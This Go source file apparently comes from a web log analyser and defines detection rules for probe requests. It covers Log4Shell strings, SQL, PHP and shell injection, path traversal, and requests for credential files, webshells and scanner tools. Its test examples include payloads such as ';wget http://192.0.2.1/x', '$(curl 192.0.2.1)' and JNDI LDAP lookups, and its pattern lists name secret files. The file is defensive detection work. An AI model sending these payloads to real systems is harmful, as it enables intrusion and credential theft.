package main

import (
	"encoding/hex"
	"fmt"
	"hash/fnv"
	"slices"
	"strings"
)

// Probes: requests that look for a weakness. A probe is known by what it asks
// for, never by the answer alone: programs that sync files or poll a home
// server collect thousands of harmless 4xx answers a day. The list below
// labels requests for the "Suspicious" view and tells the ban (ban.go) which
// ones count.
//
// The list is part of the program and changes only with a release; nothing is
// downloaded. When it changes, stored days are counted again with the new list
// (see probeTableSum), so that a new pattern also finds old probes.

// probeDate is the day the list was last changed; the page shows it.
const probeDate = "2026-12-28"

// probeCode is raised when the code below (not the list) comes to another
// answer for some request, so that stored days are counted again.
const probeCode = 1

// The kinds of probe. The page has a name for each.
const (
	kindSecret = "secret" // files with passwords or keys in them
	kindWP     = "wp"
	kindInject = "inject" // code in the request
	kindTrick  = "trick"  // a path that leads out of the site
	kindAdmin  = "admin"  // login and control pages of other software
	kindDoor   = "door"   // scripts that intruders leave to come back
	kindTool   = "tool"   // a scanner that names itself
)

var probeKinds = []string{kindSecret, kindWP, kindInject, kindTrick, kindAdmin, kindDoor, kindTool}

// when says which requests that fit a pattern count as a probe.
type when int

const (
	always   when = iota // nobody asks for this by accident
	notFound             // ordinary where the software is installed: only where the site says it is not there
	foreign              // the site's own pages ask for this too: only when the request is known not to come from them
)

// A probeRule is one pattern. All text is in lower case and is compared with
// the request after plainForm has undone its encoding.
type probeRule struct {
	id    string // stored in the events files (Event.Probe): never give it another meaning
	kind  string
	group string // the software meant. No server has several of these, see hostAnswers
	name  string // what the page calls it
	when  when
	mute  bool     // the address answers 2xx whether or not it is weak
	file  []string // the last part of the path
	dir   []string // any part of the path
	top   []string // the first part of the path, with at most one more after it: deeper paths are of software that is there
	tail  []string // the last parts of the path
	route []string // a WordPress REST route, in either of its forms
	text  []string // anywhere in the path or the query
	ua    []string // anywhere in the user agent
	at    uint8    // its place in the list, counted from 1
	like  []string // examples, tried by the tests ("UA: ..." is a user agent)
}

var probeRules = []probeRule{
	{id: "jndi", kind: kindInject, group: "java", name: "Log4Shell (Java)",
		text: []string{"${jndi:", "${${", "${lower:", "${upper:", "${::-", "${env:"}, ua: []string{"${jndi:", "${${", "${lower:", "${::-"},
		like: []string{"/?q=${jndi:ldap://192.0.2.1/a}", "/${${::-j}ndi:rmi://192.0.2.1}", "UA: ${jndi:dns://192.0.2.1}"}},
	{id: "java", kind: kindInject, group: "java", name: "Java code",
		text: []string{"class.module.classloader", "java.lang.runtime", "java.lang.processbuilder", "#_memberaccess"},
		like: []string{"/?class.module.classLoader.resources.context.parent.pipeline.first.pattern=x"}},
	{id: "php", kind: kindInject, group: "php", name: "PHP code",
		text: []string{"<?php", "<?=", "allow_url_include", "auto_prepend_file", "php://input", "php://filter", "call_user_func_array", "invokefunction", "base64_decode("},
		like: []string{"/?-d+allow_url_include%3d1", "/index.php?lang=<?=shell_exec('id')?>"}},
	{id: "sql", kind: kindInject, group: "sql", name: "SQL injection",
		text: []string{"' or '1'='1", "' or 1=1", "or 1=1--", "waitfor delay '", "xp_cmdshell", "extractvalue(", "updatexml(", "benchmark("},
		like: []string{"/?id=1%27%20or%20%271%27=%271", "/?id=-1+union+select+1,2,3"}}, // "union select": see sqlUnion
	{id: "shell", kind: kindInject, group: "shell", name: "shell command",
		text: []string{"${ifs}"}, ua: []string{"() { :", "() { _;"},
		like: []string{"/?ip=1;wget+http://192.0.2.1/x", "/?cmd=$(curl%20192.0.2.1)", "UA: () { :;}; /bin/id"}}, // see shellCall
	{id: "script", kind: kindInject, group: "script", name: "script in the address",
		text: []string{"<script>alert(", "onerror=alert(", "onload=alert("},
		like: []string{"/?q=%3Cscript%3Ealert(1)%3C/script%3E"}},
	{id: "phpunit", kind: kindInject, group: "phpunit", name: "PHPUnit", file: []string{"eval-stdin.php"},
		like: []string{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"}},
	{id: "ignition", kind: kindInject, group: "laravel", name: "Laravel Ignition", tail: []string{"_ignition/execute-solution", "_ignition/health-check"},
		like: []string{"/_ignition/execute-solution"}},

	{id: "climb", kind: kindTrick, group: "path", name: "path out of the site",
		like: []string{"/../../etc/passwd", "/static/%2e%2e/secret", "/%252e%252e%252fx", "/a?file=../../../x", "/a%00.php"}}, // see climbs
	{id: "sysfile", kind: kindTrick, group: "path", name: "system file",
		text: []string{"/etc/passwd", "/etc/shadow", "/win.ini", "/boot.ini", "/proc/self/", "/web-inf/web.xml"},
		like: []string{"/?page=/etc/passwd", "/x/WEB-INF/web.xml", "/?f=C:%5CWindows%5Cwin.ini"}},

	{id: "env", kind: kindSecret, group: "env", name: ".env (passwords of the application)", // see secretFile
		like: []string{"/.env", "/api/.env.production", "/.env~", "/.env_old"}},
	{id: "vcs", kind: kindSecret, group: "vcs", name: "source code folder (.git)", dir: []string{".git", ".svn", ".hg", ".bzr"},
		like: []string{"/.git/config", "/app/.svn/wc.db"}},
	{id: "keys", kind: kindSecret, group: "keys", name: "keys and logins",
		dir: []string{".aws", ".ssh", ".docker", ".kube", ".azure", ".gcloud", ".gnupg"},
		file: []string{".git-credentials", ".npmrc", ".pypirc", ".htpasswd", ".netrc", ".pgpass", ".bash_history", "id_rsa", "id_ed25519",
			"service-account.json", "serviceaccountkey.json"},
		top:  []string{"credentials.json"}, // elsewhere it is a page of n8n
		tail: []string{".vscode/sftp.json"},
		like: []string{"/.aws/credentials", "/id_rsa", "/service-account.json", "/.vscode/sftp.json"}},
	{id: "compose", kind: kindSecret, group: "compose", name: "Docker Compose file", file: []string{"docker-compose.yml", "docker-compose.yaml"},
		like: []string{"/docker-compose.yml"}},
	{id: "dump", kind: kindSecret, group: "dump", name: "database copy", // see secretFile
		like: []string{"/backup.sql", "/old/dump.sql.gz"}},
	{id: "phpinfo", kind: kindSecret, group: "php", name: "PHP settings page", file: []string{"phpinfo.php"}, tail: []string{"_profiler/phpinfo"},
		like: []string{"/phpinfo.php", "/_profiler/phpinfo"}},
	{id: "actuator", kind: kindSecret, group: "java", name: "Spring Boot settings", tail: []string{"actuator/env", "actuator/heapdump", "actuator/configprops", "actuator/gateway/routes"},
		like: []string{"/actuator/env", "/manage/actuator/heapdump"}},
	{id: "wp-config", kind: kindSecret, group: "wordpress", name: "copy of WordPress's configuration", // see secretFile
		like: []string{"/wp-config.php.bak", "/wp-config.old", "/.wp-config.php.swp", "/wp-config.php~"}},
	{id: "wp-log", kind: kindSecret, group: "wordpress", name: "WordPress error log", tail: []string{"wp-content/debug.log"},
		like: []string{"/wp-content/debug.log"}},

	{id: "wp-batch", kind: kindWP, group: "wordpress", name: "WordPress batch calls", when: foreign, mute: true, route: []string{"/batch/v1"},
		like: []string{"/wp-json/batch/v1", "/?rest_route=/batch/v1"}},
	{id: "wp-users", kind: kindWP, group: "wordpress", name: "list of WordPress users", when: foreign, route: []string{"/wp/v2/users"},
		like: []string{"/wp-json/wp/v2/users", "/?rest_route=/wp/v2/users"}},
	{id: "wp-setup", kind: kindWP, group: "wordpress", name: "WordPress setup", when: notFound, tail: []string{"wp-admin/install.php", "wp-admin/setup-config.php", "wp-includes/wlwmanifest.xml"},
		like: []string{"/wp-admin/install.php", "/blog/wp-includes/wlwmanifest.xml"}},
	{id: "wp-login", kind: kindWP, group: "wordpress", name: "WordPress login", when: notFound, file: []string{"wp-login.php", "xmlrpc.php"},
		like: []string{"/wp-login.php", "/xmlrpc.php"}},

	{id: "dbadmin", kind: kindAdmin, group: "dbadmin", name: "database control page", when: notFound, top: []string{"phpmyadmin", "pma", "myadmin", "dbadmin"}, file: []string{"adminer.php"},
		like: []string{"/phpmyadmin/", "/adminer.php"}},
	{id: "server", kind: kindAdmin, group: "server", name: "control page of a server program", when: notFound,
		top: []string{"server-status", "solr", "geoserver", "druid", "jenkins", "telescope"}, tail: []string{"manager/html", "info.php", "solr/admin/info/system", "solr/admin/cores", "druid/indexer/v1/sampler"},
		like: []string{"/manager/html", "/solr/admin/info/system", "/info.php"}},
	{id: "device", kind: kindAdmin, group: "device", name: "router, camera or VPN page", when: notFound,
		top:  []string{"cgi-bin", "boaform", "goform", "hnap1", "dana-na", "sslvpn", "+cscoe+", "owa", "ecp"},
		file: []string{"setup.cgi"}, tail: []string{"remote/fgt_lang", "boaform/admin/formlogin", "cgi-bin/luci/;stok=/locale",
			"dana-na/auth/url_default/welcome.cgi", "owa/auth/logon.aspx"},
		like: []string{"/boaform/admin/formLogin", "/cgi-bin/luci/", "/remote/fgt_lang?lang=x"}},

	// Only names that no ordinary site gives a page. Such scanners also try
	// about.php, alfa.php and a hundred more that one might.
	{id: "webshell", kind: kindDoor, group: "webshell", name: "back door left by an intruder",
		file: []string{"alfa-rex.php", "alfa-rex.php7", "alfa-rex2.php7", "alfanew.php", "alfanew.php7", "alfa-ioxi.php", "ioxi-o.php", ".alf.php",
			"gecko.phpa", "gecko-new.php", "gecko-litespeed.php", "adminfuns.php", "moddofuns.php", "filefuns.php", "hplfuns.php",
			"wp-conflg.php", "conflg.php", "wp-good.php", "wp-wlx.php", "wp-xmc.php", "wp-menhu.php", "wp-yich.php", "yich.php", "wp-fmfile.php",
			"wp-matcha1.php", "wp-classs-editor.php", "xmrlpc.php", "xmlrc.php", "xmlpc.php", "lock360.php", "shadow-bot.php", "ehp-sarang.php",
			"priv8.php", "pwnd.php", "lufix.php", "xl9.php", "wso.php", "zwso.php", "b374k.php", "hehehehe.php", "3pjcpmfsd8b.php", "txets.php",
			"shell20211028.php", "wpr_shell.php", "0byte.php", "hbypass.php", "baxa1.php", "baxa1.php8", "makeasmtp.php", "mer_gagal.php",
			"achuchiry.php", "bdkr28wp.php"},
		like: []string{"/alfanew.php7", "/wp-content/uploads/wp-conflg.php"}},

	// Services that look at the whole internet (Censys, Shodan) are not here:
	// they ask for the front page, and Traffic lists them.
	{id: "tool", kind: kindTool, group: "tool", name: "scanner tool", mute: true,
		ua: []string{"nuclei", "nikto", "sqlmap", "wpscan", "zgrab", "masscan", "nmap", "gobuster", "dirbuster", "feroxbuster", "fuzz faster u fool",
			"wfuzz", "acunetix", "nessus", "openvas", "w3af", "zmeu", "jorgee"},
		like: []string{"UA: Mozilla/5.00 (Nikto/2.5.0)", "UA: sqlmap/1.8 (https://sqlmap.org)"}},
}

// Files of a person, as a sync program or a code hosting site names them. They
// may be called anything, so only code and climbing paths are looked for here.
var keptFiles = []string{"/remote.php/", "/public.php/", "/dav/", "/webdav/", "/seafhttp/", "/api/contents/", "/api/resources/",
	"/api/raw/", "/api/tus/", "/api/v1/repos/", "/api/v4/projects/", "/src/branch/", "/src/commit/", "/src/tag/", "/raw/branch/", "/raw/commit/", "/raw/tag/",
	"/commits/branch/", "/blame/branch/", "/blame/commit/", "/media/branch/", "/media/commit/", "/_edit/", "/blob/", "/tree/", "/-/"}

// kept reports whether a path is that of such a file.
func kept(p string) bool {
	return hasAny(p, keptFiles) || strings.HasPrefix(p, "/lib/") && strings.Contains(p, "/file/") // Seafile
}

var probeByID, probeFile, probeDir, probeTop, probeRoute = func() (byID, file, dir, top, route map[string]*probeRule) {
	byID, file, dir, top, route = map[string]*probeRule{}, map[string]*probeRule{}, map[string]*probeRule{}, map[string]*probeRule{}, map[string]*probeRule{}
	for i := range probeRules {
		r := &probeRules[i]
		byID[r.id], r.at = r, uint8(i+1)
		for _, set := range []struct {
			names []string
			m     map[string]*probeRule
		}{{r.file, file}, {r.dir, dir}, {r.top, top}, {r.route, route}} {
			for _, n := range set.names {
				set.m[n] = r
			}
		}
	}
	return
}()

// probeTail: the last part of a path -> the patterns of several parts that end with it.
type tailRule struct {
	tail string // with the slash in front
	rule *probeRule
}

var probeTail = func() map[string][]tailRule {
	m := map[string][]tailRule{}
	for i := range probeRules {
		for _, t := range probeRules[i].tail {
			last := t[strings.LastIndexByte(t, '/')+1:]
			m[last] = append(m[last], tailRule{"/" + t, &probeRules[i]})
		}
	}
	return m
}()

// probeTableSum names the list and the code that reads it: days counted with
// another one are counted again.
func probeTableSum() string {
	h := fnv.New64a()
	fmt.Fprintf(h, "%d %q", probeCode, keptFiles)
	for _, r := range probeRules {
		fmt.Fprintf(h, "%q %q %q %d %v %q %q %q %q %q %q %q", r.id, r.kind, r.group, r.when, r.mute, r.file, r.dir, r.top, r.tail, r.route, r.text, r.ua)
	}
	return hex.EncodeToString(h.Sum(nil))
}

var probeSum = probeTableSum()

// maxDecode is how often an encoding is undone: one round is normal, attackers
// use two or three to get past a filter.
const maxDecode = 3

// unescape undoes one round of percent-encoding. What is not an escape is
// left as it is.
func unescape(s string) string {
	i := strings.IndexByte(s, '%')
	if i < 0 {
		return s
	}
	out := make([]byte, i, len(s))
	copy(out, s)
	for ; i < len(s); i++ {
		if s[i] == '%' && i+2 < len(s) {
			if a, b := unhex(s[i+1]), unhex(s[i+2]); a >= 0 && b >= 0 {
				out = append(out, byte(a<<4|b))
				i += 2
				continue
			}
		}
		out = append(out, s[i])
	}
	return string(out)
}

func unhex(c byte) int {
	switch {
	case c >= '0' && c <= '9':
		return int(c - '0')
	case c >= 'a' && c <= 'f':
		return int(c-'a') + 10
	case c >= 'A' && c <= 'F':
		return int(c-'A') + 10
	}
	return -1
}

// plainForm undoes the encoding of a path or a query, up to maxDecode times,
// and writes it in lower case with "/" for "\". rounds is how often there was
// something to undo.
func plainForm(s string) (plain string, rounds int) {
	for rounds < maxDecode {
		t := unescape(s)
		if len(t) == len(s) { // an escape is longer than what it stands for
			break
		}
		s = t
		rounds++
	}
	for i := 0; i < len(s); i++ {
		if c := s[i]; c >= 'A' && c <= 'Z' || c == '\\' {
			b := []byte(s) // byte by byte: what is no UTF-8 must stay as it is
			for ; i < len(b); i++ {
				if c := b[i]; c >= 'A' && c <= 'Z' {
					b[i] = c + 'a' - 'A'
				} else if c == '\\' {
					b[i] = '/'
				}
			}
			return string(b), rounds
		}
	}
	return s, rounds
}

// noProbe in Event.Probe: the whole query showed that the request is none.
const noProbe = "-"

// probeOf returns the pattern a stored request counts as a probe for, or nil.
// inPath reports that the path itself is what was asked for; otherwise it is
// the query or the user agent, which a page may ignore.
func probeOf(e *Event) (r *probeRule, inPath bool) {
	if e.Probe == noProbe {
		return nil, false
	}
	if e.Probe != "" { // seen in a query that was not stored
		r = probeByID[e.Probe]
	}
	if r == nil {
		r, inPath = findProbe(e.Path, e.Query, e.UA)
	}
	if r == nil {
		return nil, false
	}
	switch r.when {
	case notFound:
		if !gone(uint16(e.Status)) && !e.Banned() { // refused before the site could answer
			return nil, false
		}
	case foreign:
		if e.Src == "log" || e.Src == "" || e.Ref == e.Host {
			return nil, false
		}
	}
	return r, inPath
}

// findProbe returns the pattern a request fits, or nil, going by the request
// alone.
func findProbe(path, query, ua string) (r *probeRule, inPath bool) {
	p, _ := plainForm(path)
	q, rounds := "", 0
	if query != "" {
		q, rounds = plainForm(strings.ReplaceAll(query, "+", " "))
	}
	// Code first: what carries it matters less. A path is searched only when
	// it holds a character that ordinary paths do not have.
	if strings.ContainsAny(p, "<${(;|'`") {
		if r := codeIn(p); r != nil && !kept(p) {
			return r, true
		}
	}
	if q != "" {
		if r := codeIn(q); r != nil {
			return r, false
		}
	}
	byUA := parseUA(ua).probe
	if byUA != nil && byUA.kind == kindInject {
		return byUA, false
	}
	switch climb, sysfile := probeByID["climb"], probeByID["sysfile"]; {
	case climbs(path, p):
		return climb, true
	case strings.Count(q, "../") >= 3 || rounds > 1 && strings.Contains(q, "../"):
		return climb, false
	case hasAny(p, sysfile.text) && !kept(p):
		return sysfile, true
	case q != "" && hasAny(q, sysfile.text):
		return sysfile, false
	}
	if r := fileProbe(p); r != nil && !kept(p) {
		return r, true
	}
	if r, inPath := routeProbe(p, q); r != nil {
		return r, inPath
	}
	return byUA, false
}

// toPHP reports whether a web server would hand a path to PHP: a part of it
// ends in .php, .php7, .phtml and the like, but not in .php~.
func toPHP(path string) bool {
	p, _ := plainForm(path)
	for more := true; more; {
		var part string
		part, p, more = strings.Cut(p, "/")
		ext := part[strings.LastIndexByte(part, '.')+1:]
		if len(ext) == len(part) { // no dot
			continue
		}
		if kind, ok := strings.CutPrefix(ext, "php"); ok && (kind == "" || len(kind) == 1 && (letter(kind[0]) || kind[0] >= '0' && kind[0] <= '9')) || ext == "phtml" {
			return true
		}
	}
	return false
}

func hasAny(s string, list []string) bool {
	return slices.ContainsFunc(list, func(t string) bool { return strings.Contains(s, t) })
}

// uaProbe returns the pattern a user agent (in lower case) fits. parseUA keeps
// the answer.
func uaProbe(ua string) *probeRule {
	for i := range probeRules {
		if slices.ContainsFunc(probeRules[i].ua, func(t string) bool { return hasWord(ua, t) }) {
			return &probeRules[i]
		}
	}
	return nil
}

func letter(c byte) bool { return c >= 'a' && c <= 'z' }

// hasWord finds word in s where it does not go on as a longer one: "nmap", but
// not in "openmaps".
func hasWord(s, word string) bool {
	for at := 0; ; {
		i := strings.Index(s[at:], word)
		if i < 0 {
			return false
		}
		i += at
		end := i + len(word)
		if !(i > 0 && letter(word[0]) && letter(s[i-1])) && !(end < len(s) && letter(word[len(word)-1]) && letter(s[end])) {
			return true
		}
		at = i + 1
	}
}

// codeIn returns the pattern of code that s, in plain form, holds.
func codeIn(s string) *probeRule {
	if shellCall(s) { // first, for it reads the line ends that are spaces to the others
		return probeByID["shell"]
	}
	if strings.Contains(s, "/**/") { // a comment in place of a space
		s = strings.ReplaceAll(s, "/**/", " ")
	}
	if strings.ContainsAny(s, "\t\n\v\f\r") {
		s = blanks.Replace(s)
	}
	for i := range probeRules {
		if r := &probeRules[i]; r.kind == kindInject && hasAny(s, r.text) {
			return r
		}
	}
	if sqlUnion(s) {
		return probeByID["sql"]
	}
	return nil
}

var blanks = strings.NewReplacer("\t", " ", "\n", " ", "\v", " ", "\f", " ", "\r", " ")

// sqlUnion finds "union select" with a list of columns after it. The words
// alone may be what somebody searches for.
func sqlUnion(s string) bool {
	for {
		_, rest, ok := strings.Cut(s, "union ")
		if !ok {
			return false
		}
		s = rest
		rest = strings.TrimPrefix(strings.TrimLeft(rest, " ("), "all ")
		if rest, ok = strings.CutPrefix(strings.TrimLeft(rest, " "), "select "); ok {
			first, _, _ := strings.Cut(strings.TrimLeft(rest, " "), " ")
			if strings.Contains(first, ",") || first == "null" || strings.HasPrefix(first, "null-") || strings.Contains(first, "(") || strings.Contains(first, "@@") {
				return true
			}
		}
	}
}

// shellCall finds a command after the sign that begins a new one: "; wget x".
func shellCall(s string) bool {
	for _, cmd := range []string{"wget ", "curl ", "/bin/sh", "/bin/bash", "cat /", "chmod "} {
		for rest := s; ; {
			i := strings.Index(rest, cmd)
			if i < 0 {
				break
			}
			before := strings.TrimRight(rest[:i], " ")
			if n := len(before); n > 0 && (strings.IndexByte(";|&`\n", before[n-1]) >= 0 || strings.HasSuffix(before, "$(")) {
				return true
			}
			rest = rest[i+len(cmd):]
		}
	}
	return false
}

// climbs reports whether a path uses ".." the way only an attacker does: to
// get above the top of the site, or written so that a filter does not see it.
// A program that puts addresses together carelessly sends "/blog/../a.png",
// which is neither. Also here: a zero byte, and "." or "/" in a wrong encoding.
func climbs(raw, plain string) bool {
	if strings.IndexByte(plain, 0) >= 0 || strings.Contains(plain, "\xc0\xae") || strings.Contains(plain, "\xc0\xaf") {
		return true
	}
	if !strings.Contains(plain, "..") {
		return false
	}
	depth, ups, open := 0, 0, 0
	for _, seg := range strings.Split(plain, "/") {
		seg, _, _ = strings.Cut(seg, ";") // "..;" is ".." to some Java servers
		switch seg {
		case "", ".":
		case "..":
			ups++
			if depth--; depth < 0 {
				return true
			}
		default:
			depth++
		}
	}
	for _, seg := range strings.Split(raw, "/") {
		if seg == ".." {
			open++
		}
	}
	return ups > open
}

// fileProbe finds a pattern of the file, folder and top patterns in a path.
func fileProbe(p string) *probeRule {
	var best *probeRule
	take := func(r *probeRule) { // one that always counts is worth more
		if r != nil && (best == nil || best.when != always && r.when == always) {
			best = r
		}
	}
	first, last, parts := "", "", 0
	for rest := p; rest != ""; {
		var seg string
		if seg, rest, _ = strings.Cut(rest, "/"); seg == "" {
			continue
		}
		if parts++; parts == 1 {
			first = seg
		}
		take(probeDir[seg])
		last = seg
	}
	if parts <= 2 {
		take(probeTop[first])
	}
	take(probeFile[last])
	take(secretFile(last))
	if tails := probeTail[last]; tails != nil {
		for strings.Contains(p, "//") {
			p = strings.ReplaceAll(p, "//", "/")
		}
		p = strings.TrimSuffix(p, "/")
		for _, t := range tails {
			if strings.HasSuffix(p, t.tail) {
				take(t.rule)
			}
		}
	}
	return best
}

var dumpNames = map[string]bool{"backup": true, "dump": true, "database": true, "db": true, "mysql": true, "data": true, "site": true, "wordpress": true,
	"wp": true, "www": true, "localhost": true, "db_backup": true, "db-backup": true, "database_backup": true, "mysqldump": true}

// secretFile knows the files that come under many names: .env and
// .env.production, copies of wp-config.php, copies of a database.
func secretFile(name string) *probeRule {
	if rest, ok := strings.CutPrefix(name, ".env"); ok && (rest == "" || strings.IndexByte(".-_~0123456789", rest[0]) >= 0) {
		return probeByID["env"]
	}
	if rest, ok := strings.CutPrefix(strings.TrimPrefix(name, "."), "wp-config"); ok && rest != "" && strings.IndexByte(".-_~", rest[0]) >= 0 &&
		name != "wp-config.php" && name != "wp-config-sample.php" {
		return probeByID["wp-config"]
	}
	if base, ext, ok := strings.Cut(name, ".sql"); ok && dumpNames[base] && (ext == "" || ext[0] == '.') {
		return probeByID["dump"]
	}
	return nil
}

// routeProbe finds a WordPress REST route, which has two addresses:
// /wp-json/batch/v1 and /?rest_route=/batch/v1.
func routeProbe(p, q string) (r *probeRule, inPath bool) {
	route := ""
	if strings.Contains(q, "rest") {
		route = param(q, "rest_route")
	}
	if i := strings.Index(p, "/wp-json/"); route == "" && i >= 0 {
		route, inPath = p[i+len("/wp-json"):], true
	}
	if route == "" {
		return nil, false
	}
	for strings.Contains(route, "//") {
		route = strings.ReplaceAll(route, "//", "/")
	}
	r = probeRoute[strings.TrimSuffix(route, "/")]
	if r != nil && r.id == "wp-users" && param(q, "context") == "edit" {
		return nil, false // needs a login: the site's own programs, or a refusal
	}
	return r, inPath
}

// param returns the value of a query parameter as PHP reads it: the last one
// of that name counts, and ".", " " or "[" in a name is "_".
func param(q, name string) (value string) {
	for more := true; more; {
		var part string
		part, q, more = strings.Cut(q, "&")
		n, v, _ := strings.Cut(part, "=")
		if len(n) >= len(name) && phpName.Replace(strings.TrimLeft(n, " ")) == name {
			value = v
		}
	}
	return value
}

var phpName = strings.NewReplacer(".", "_", " ", "_", "[", "_")
